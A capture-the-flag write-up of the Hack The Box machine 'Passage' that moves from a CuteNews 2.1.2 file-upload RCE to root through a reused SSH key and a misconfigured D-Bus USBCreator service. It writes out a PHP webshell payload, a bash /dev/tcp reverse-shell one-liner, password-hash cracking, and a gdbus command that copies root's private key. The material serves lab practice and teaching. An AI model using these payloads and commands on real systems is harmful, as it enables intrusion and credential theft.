# HTB: Passage — Writeup

**Target:** `10.129.86.14`
**Difficulty:** Medium
**OS:** Linux (Ubuntu 16.04)
**Attacker shell prompt:** `┌──(iamwhoiam㉿stp369)-[~/passage]` / `└─$`

![Machine info](images/01-machine-info.png)

## Summary

Passage is a medium Linux box running an outdated **CuteNews 2.1.2** CMS, vulnerable to an authenticated arbitrary file upload / RCE (CVE-2019-11447). After gaining a `www-data` shell, a cracked password hash pulled straight out of CuteNews's own flat-file "database" gives access as `paul`, whose `.ssh` directory contains a *reused* private key belonging to `nadav`. From `nadav`, a misconfigured D-Bus/PolicyKit service (`com.ubuntu.USBCreator`) that performs no real authentication check lets any local user copy arbitrary files as root — used here to exfiltrate root's own SSH private key.

## 1. Reconnaissance

### Nmap

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ nmap -sV -sC -T4 10.129.86.14
```

![Nmap scan](images/02-nmap.png)

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Passage News
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

SSH and a single HTTP site, "Passage News".

### Site recon

![Passage News homepage](images/03-passage-news-home.png)

A Lorem-ipsum blog with a handful of posts. Viewing the page source shows individual post authors, including `Paul Coles` (`mailto:paul@passage.htb`) and `admin` (`mailto:nadav@passage.htb`) — both email addresses confirm real usernames on the box ahead of time.

![Page source — post authors](images/04-page-source-author.png)

Scrolling to the footer of the page source reveals the CMS powering the site:

![Page source — CuteNews footer credit](images/05-page-source-cutenews.png)

```html
CuteNews</a></div><!-- News Powered by CuteNews: http://cutephp.com/ -->
```

Navigating to the CuteNews admin panel confirms the version in its own login page footer:

![CuteNews 2.1.2 login page](images/06-cutenews-login.png)

```
Powered by CuteNews 2.1.2 © 2002–2027 CutePHP.
```

### Finding the vulnerability

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ google "CuteNews 2.1.2 exploit"
```

![Google search results for CuteNews 2.1.2 CVE](images/07-google-cve-search.png)

CuteNews 2.1.2 is vulnerable to **CVE-2019-11447** — an authenticated `avatar_file` arbitrary file upload leading to remote code execution (EDB-ID 48800).

![Exploit-DB 48800 page](images/08-exploitdb-48800.png)

## 2. Gaining a Foothold

### Running the exploit

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ python3 48800.1
```

![Running the exploit — dumping user hashes](images/09-exploit-run-hashes.png)

The script's workflow:
1. Dumps every user's SHA-256 password hash straight out of CuteNews's flat-file store (useful for later offline cracking).
2. Registers a throwaway account.
3. Logs in and uploads a PHP webshell disguised as a `.gif` avatar (`GIF8;\n<?php system($_REQUEST['cmd']) ?>`), bypassing the extension filter.
4. Drops into an interactive `cmd>` shell.

```
Enter the URL> http://10.129.86.14
================================================================
Users SHA-256 HASHES TRY CRACKING THEM WITH HASHCAT OR JOHN
================================================================
7144a8b531c27a60b51d81ae16be3a81cef722e11b43a26fde0ca97f9e1485e1
4bdd0a0bb47fc9f66cbf1a8982fd2d344d2aec283d1afaebb4653ec3954dff88
e26f3e86d1f8108120723ebe690e5d3d61628f4130076ec6cb43f16f497273cd
f669a6f691f98ab0562356c0cd5d5e7dcdc20a07941c86adcfce9af3085fbeca
4db1f0bfd63be058d4ab04f18f65331ac11bb494b5792c480faf7fb0c40fa9cc
================================================================

=============================
Registering a users
=============================
[+] Registration successful with username: 3L3W7q4ZLQ and password: 3L3W7q4ZLQ

=======================================================
Sending Payload
=======================================================
signature_key: d2412f7bfbb164b8ebd9c58929cf0c71-3L3W7q4ZLQ
signature_dsi: 5f69a7088b62d65898aa214a7c47e607
logged in user: 3L3W7q4ZLQ
============================
Dropping to a SHELL
============================

command > whoami
www-data

command > bash -c 'bash -i >& /dev/tcp/10.10.14.203/369 0>&1'
```

![Exploit shell — whoami confirms www-data](images/10-exploit-shell-whoami.png)

### Catching the reverse shell and stabilizing

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ nc -lvnp 369
```

![nc catching the shell, spawning a pty](images/11-nc-catch-pty.png)

```
connect to [10.10.14.203] from (UNKNOWN) [10.129.86.14] 37576
www-data@passage:/var/www/html/CuteNews/uploads$ ls
avatar_3L3W7q4ZLQ_3L3W7q4ZLQ.php
avatar_egre55_ykxnacpt.php
avatar_hacker_jpyoyskt.php
avatar_stp_avatar_new_avatar.php
www-data@passage:/var/www/html/CuteNews/uploads$ python -c 'import pty; pty.spawn("/bin/bash")'
```

Backgrounded and stabilized:

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ stty raw -echo;fg
```

![Stabilized shell, TERM set, /etc/passwd enumeration](images/12-stabilized-shell-passwd.png)

```
www-data@passage:/var/www/html/CuteNews/uploads$ export TERM=xterm
www-data@passage:/var/www/html/CuteNews/uploads$ cat /etc/passwd
```

(both commands shown with the target shell's own `www-data@passage` prompt, since they were run in the reverse shell, not at the attacker's local terminal)

`/etc/passwd` confirms the two real users seen earlier on the site: `nadav` (uid 1000) and `paul` (uid 1001).

## 3. Lateral Movement

### Dumping CuteNews's flat-file user store

CuteNews stores user records as base64-encoded, PHP-serialized data behind a `die()` guard (to block direct web access) inside `cdata/users/`. Since we already have a shell, that guard is irrelevant — grep past it, base64-decode, and split entries onto their own lines for readability:

```
www-data@passage:/var/www/html/CuteNews/cdata/users$ grep -r -h "php" -v /var/www/html/CuteNews/cdata/users/ | base64 -d | sed "s/}}/}}\n/g"
```

![Decoded user records, part 1](images/13-cdata-users-dump1.png)

![Decoded user records, part 2 — su paul](images/14-cdata-users-dump2-suswitch.png)

This surfaces each account's serialized PHP array, including password hashes — notably `paul-coles`'s:

```
s:4:"pass";s:64:"e26f3e86d1f8108120723ebe690e5d3d61628f4130076ec6cb43f16f497273cd";
```

An email→username index entry elsewhere in the same dump confirms the mapping:

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ echo "YToxOntzOjU6ImVtYWlsIjthOjE6e3M6MTY6InBhdWxAcGFzc2FnZS5odGIiO3M6MTA6InBhdWwtY29sZXMiO319" | base64 -d
a:1:{s:5:"email";a:1:{s:16:"paul@passage.htb";s:10:"paul-coles";}}
```

### Cracking the hash with John the Ripper

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ echo "e26f3e86d1f8108120723ebe690e5d3d61628f4130076ec6cb43f16f497273cd" > hash

┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ john hash --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-SHA256
fopen: /usr/share/wordlists/rockyou.txt: No such file or directory
```

(`rockyou.txt` needed to be unzipped first — `/usr/share/wordlists/rockyou.txt.gz` on Kali/Parrot)

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ john hash --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-SHA256
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-SHA256 [SHA256 256/256 AVX2 8x])
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
atlanta1         (?)
1g 0:00:00:00 DONE (2027-01-02 15:17) 6.667g/s 436906p/s 436906c/s 436906C/s 123456..sabrina7
Use the "--show --format=Raw-SHA256" options to display all of the cracked passwords reliably
Session completed
```

![Cracking paul's hash with John the Ripper](images/13b-john-crack-hash.png)

`paul`'s password cracks to **`atlanta1`**, which then works directly as his system password:

```
www-data@passage:/var/www/html/CuteNews/cdata/users$ su paul
Password:
paul@passage:~$ cat user.txt
34409b5fdfc3a304d8f2cb3fa4b2d41c
```

### User flag

```
34409b5fdfc3a304d8f2cb3fa4b2d41c
```

### Pivoting to `nadav` via a reused SSH key

`paul`'s `authorized_keys` shows a key belonging to `nadav`:

![paul's id_rsa — actually nadav's private key](images/15-paul-id-rsa.png)

```
paul@passage:~$ cat /home/paul/.ssh/authorized_keys
ssh-rsa AAAAB3NzaC1yc2E... nadav@passage
```

More interestingly, `paul`'s own `.ssh/id_rsa` **is** `nadav`'s private key — a key reuse/misplacement mistake by the box's setup:

```
paul@passage:~/.ssh$ cat id_rsa
-----BEGIN RSA PRIVATE KEY-----
...
-----END RSA PRIVATE KEY-----
```

Copied it out, fixed permissions, and logged in as `nadav`:

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ nano id_rsa
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ chmod 600 id_rsa
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ ssh -i id_rsa nadav@10.129.86.14
nadav@passage:~$ find / -perm -4000 -type f 2>/dev/null
```

![SSH as nadav, SUID enumeration](images/16-ssh-nadav-suid.png)

Standard SUID binaries only (`mount`, `su`, `sudo`, `passwd`, `pkexec`, etc.) — nothing obviously exploitable there.

## 4. Privilege Escalation — D-Bus / PolicyKit `USBCreator`

Passage runs a D-Bus service, `com.ubuntu.USBCreator`, whose `Image` method is meant to copy an ISO/image file to a USB device — as root, since writing to raw block devices needs root privileges. The service's PolicyKit (`polkit`) rule for this action is misconfigured so that **no real authentication is enforced for local/active sessions**, letting any logged-in user invoke it to copy *any* file to *any* destination path as root — a classic arbitrary-file-read-as-root primitive.

Abused it to copy root's own SSH private key into a location `nadav` can read:

```
nadav@passage:~$ gdbus call --system --dest com.ubuntu.USBCreator --object-path /com/ubuntu/USBCreator --method com.ubuntu.USBCreator.Image /root/.ssh/id_rsa /home/nadav/id_rsa true
()
```

![gdbus USBCreator call, extracted root id_rsa](images/17-gdbus-usbcreator-root-key.png)

```
nadav@passage:~$ ls -l
-rw-r--r-- 1 root root 1675 Jan  2 01:59 id_rsa
nadav@passage:~$ cat id_rsa
-----BEGIN RSA PRIVATE KEY-----
...
-----END RSA PRIVATE KEY-----
```

(both run with `nadav@passage`'s own shell prompt)

The file now belongs to `root` but is world-readable in `nadav`'s home directory — game over.

### Root shell

```
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ nano id_rsa_root
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ chmod 600 id_rsa_root
┌──(iamwhoiam㉿stp369)-[~/passage]
└─$ ssh -i id_rsa_root root@10.129.86.14
root@passage:~# cat root.txt
```

![SSH as root, root flag](images/18-ssh-root-flag.png)

### Root flag

```
337ec8996408f7d817e3123ba748797f
```

![Machine solved](images/19-solved.png)

## 5. Takeaways

- **Outdated CMS software** (CuteNews 2.1.2, last meaningfully patched years before this box) remains an easy initial foothold — always fingerprint version strings from footers/login pages and cross-reference known CVEs before brute-forcing anything.
- **Flat-file "databases"** guarded only by a PHP `die()` at the top of the file are not actually protected once code execution is achieved — the guard only stops direct HTTP access, not local file reads.
- **SSH key reuse across accounts** is a surprisingly common misconfiguration in CTF-style boxes and real environments alike: always check `authorized_keys` *and* the private `id_rsa` sitting in every compromised user's `.ssh/` directory — sometimes a user's own private key folder holds someone else's key by mistake.
- **D-Bus system services exposed with permissive PolicyKit rules** are a serious but easy-to-miss privesc surface — `busctl`, `qdbus`, or `gdbus introspect` against `--system` services is worth adding to every Linux enumeration checklist, not just SUID binaries and sudo rules.

## Tools Used

- `nmap`
- CVE-2019-11447 exploit script (CuteNews 2.1.2 RCE, EDB-ID 48800)
- `hashcat` / `john` (offline SHA-256 cracking)
- `gdbus` (D-Bus/PolicyKit `USBCreator` abuse)
- `ssh`

---
